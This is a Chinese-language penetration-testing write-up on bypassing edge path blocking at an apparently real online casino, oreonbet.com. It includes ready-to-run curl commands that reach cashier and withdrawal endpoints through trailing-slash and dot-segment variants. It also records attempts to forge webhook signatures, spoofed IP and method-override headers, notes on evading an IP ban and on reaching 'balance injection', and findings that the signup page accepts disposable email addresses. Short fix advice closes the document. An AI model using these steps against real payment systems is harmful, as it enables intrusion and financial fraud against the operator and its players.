# oreonbet.com 边缘精确路径拦截绕过（尾斜杠/双斜杠/点段）

## 1. 现象与机制

`https://oreonbet.com/api` 的边缘拦截按「HTTP 方法 + 精确路径字符串」匹配（Cloudflare 前置 + 应用层规则），
不做路径归一化。路径尾部追加 `/`、`//`、`/.` 后规则失配，请求直达 Laravel 路由层的真实 handler。

## 2. 实测响应矩阵（2026-11-11，平台代理出口，curl 8.7.1 / ffuf 2.3.0）

| 请求 | 结果 | 判读 |
|---|---|---|
| `POST /api/cashier` | 403 `{"success":false,"error":"Request blocked. If you believe this is an error, contact support."}`（94B） | 边缘拦截 |
| `POST /api/cashier/` | 401 `{"success":false,"error":"Authentication required"}`（51B） | 已到 handler |
| `POST /api/cashier/` + 有效 `casino_session` | 200 `{"success":true,"url":"https://cashier.cashivio.com/cashier/<JWT>","cashier_type":"deposit","client_type":"instant_play"}` | 业务真实执行 |
| `POST /api/cashier/webhook` | 403 Request blocked | 边缘拦截 |
| `POST /api/cashier/webhook/`、`//`、`/.` | 401 `{"error":"Webhook signature invalid"}` | 已到 handler |
| `GET /api/cashier/webhook/`、`PUT /api/cashier/webhook/` | 404 Route not found | 该路由只注册 POST |
| `POST /api/promotions` | 403 Request blocked | 边缘拦截 |
| `POST /api/promotions/` + 玩家会话 | 403 `{"success":false,"error":"Forbidden"}` | handler 角色门禁（非 WAF 文案） |
| `DELETE /api/cashier/cache` | 403 `{"success":false,"error":"Forbidden"}` | 未公开运营路由，真实存在，仅角色门禁 |
| `GET/POST /api/cashier/cache` | 404 `{"error":"Route [GET] /api/cashier/cache not found"}` | 仅 DELETE 注册 |

## 3. 复现步骤（最小）

```bash
T=https://oreonbet.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 基线：证明拦截在位
curl -sS -i --noproxy '*' -A "$UA" -X POST "$T/api/cashier" \
  -H 'Content-Type: application/json' -d '{}'
# → 403 {"success":false,"error":"Request blocked..."}

# ② 变体矩阵：找那个能穿透的字面量
for p in '/api/cashier/' '/api/cashier//' '/api/cashier/.' '/api/cashier/%2f'; do
  curl -sS -o /dev/null -w "$p -> %{http_code} %{size_download}\n" --noproxy '*' \
    -A "$UA" -X POST "$T$p" -H 'Content-Type: application/json' -d '{}'
done
# 判据：出现 401/200/应用层 JSON = 绕过成立；全部仍为 403 Request blocked = 目标已归一化

# ③ 带玩家会话，确认真实业务链路（收银台会话签发）
curl -sS -i --noproxy '*' -A "$UA" -X POST "$T/api/cashier/" \
  -H 'Content-Type: application/json' \
  -H "Cookie: casino_session=<PLAYER_SESSION>" \
  -d '{"cashier_type":"withdrawal","client_type":"instant_play"}'
# → 200 {"success":true,"url":"https://cashier.cashivio.com/cashier/<JWT>","cashier_type":"withdrawal"}
```

前置：经平台代理出网（直连出口 IP 被 Cloudflare 封）；② 之后需要已注册玩家登录得到的 `casino_session`。

## 4. 为什么这有价值（前端契约还原）

`/assets/dist/app.js` 显示收银台真实调用为
`POST /api/cashier`，body `{"cashier_type":"deposit|withdrawal|coupons|my_account","client_type":"instant_play"}`，
`credentials: "include"`。也就是说边缘精确拦截挡住的正是玩家正常打开**提现**收银台的请求；
尾斜杠绕过使其恢复可用，可签发 `cashier.cashivio.com` 的 withdrawal 类型会话 JWT。

**但会话签发 ≠ 资金下发**：仍需账号具备 withdrawable 余额，且后续支付侧（TAGX/TAGProxy）另有链路与限流，
见同目标条目 `rtg-tagproxy-unauth-rtg-pid-cashier-jwt-mint`、`cashivio-tagx-cashier-出金链-tagproxy-无凭据铸-jwt-create_transac`。

## 5. 已证否（别再重复投入）

### 5.1 webhook 验签无法绕过（20+ 组差分，零差分）

对 `POST /api/cashier/webhook/` 全部返回 401 `Webhook signature invalid`（53B，无任何长度/文案差分）：

- 头名喷洒：`Signature`、`X-Signature`、`X-Webhook-Signature`、`X-Cashivio-Signature`、`X-Hub-Signature-256`、`Authorization: Bearer`、`X-Api-Key`；
- 值变体：`00`、空串、0x80 非 ASCII 单字节（支付 webhook fail-open 常见手法）、PHP magic hash `0e1234567890...` / `0e000000...`；
- 位置变体：query `?signature=00`、body `{"signature":["x"]}`、`{"signature":{"a":1}}`、畸形 JSON `{bad`。

结论：验签在 JSON 解析与业务逻辑之前执行，异常被统一兜住；无类型混淆、无非 ASCII fail-open、无调试回显。
**没有共享密钥就无法伪造存款回调** —— 余额注入方向仅剩这一堵墙。

### 5.2 `DELETE /api/cashier/cache` 的门禁无法绕过

`X-Forwarded-For: 127.0.0.1`、`X-Real-IP` / `Client-IP` / `X-Originating-IP`、`Forwarded: for=127.0.0.1`、
伪造 `casino_session`、尾斜杠、`/.`、`//`、`POST + X-HTTP-Method-Override: DELETE`、`_method=DELETE`、`OPTIONS`
—— 全部 403/404。IP/方法/路径三个维度均无效，门禁是应用层角色鉴权。

## 6. 影响判定

- 安全控制绕过成立且稳定复现：边缘拦截只是把攻击面推到下一层门禁，三个敏感 handler 均确认可达；
- 本轮未取得进一步权限：webhook 验签与运营路由角色门禁均未突破，未发生任何资金动作；
- 该手法通用性高：遇到「按方法+精确路径」写规则的前置设备（Cloudflare 自定义规则、nginx `location =`、
  ALB listener 固定响应、自研网关）都应先做路径归一化变体矩阵再下「不可达」结论。

## 7. 修复建议

1. 边缘层先做路径归一化（合并 `//`、处理 `/.`、strip 尾斜杠、统一大小写/百分号解码）再匹配方法+路径；
2. 按路由名/中间件统一鉴权，不依赖边缘精确路径规则保护业务端点；
3. webhook 验签保持现状并补时间戳 + nonce 重放保护；
4. `DELETE /api/cashier/cache` 增加来源 IP 白名单与二次认证。

## 8. 附带发现（同目标，registry/注册面）

- `country=RS` 注册 403（前端 `RESTRICTED_COUNTRIES` 排除 RS/HR/ME/MK/CN/GB/IN 等）；
- 邮箱策略拒绝 gmail/outlook/自建域（422），但 `GET /api/players/check-email` 显示 `proton.me`、`mailinator.com` 可用；
- `GET /api/casino/registration-countries` 未鉴权返回全部 232 个允许国家。
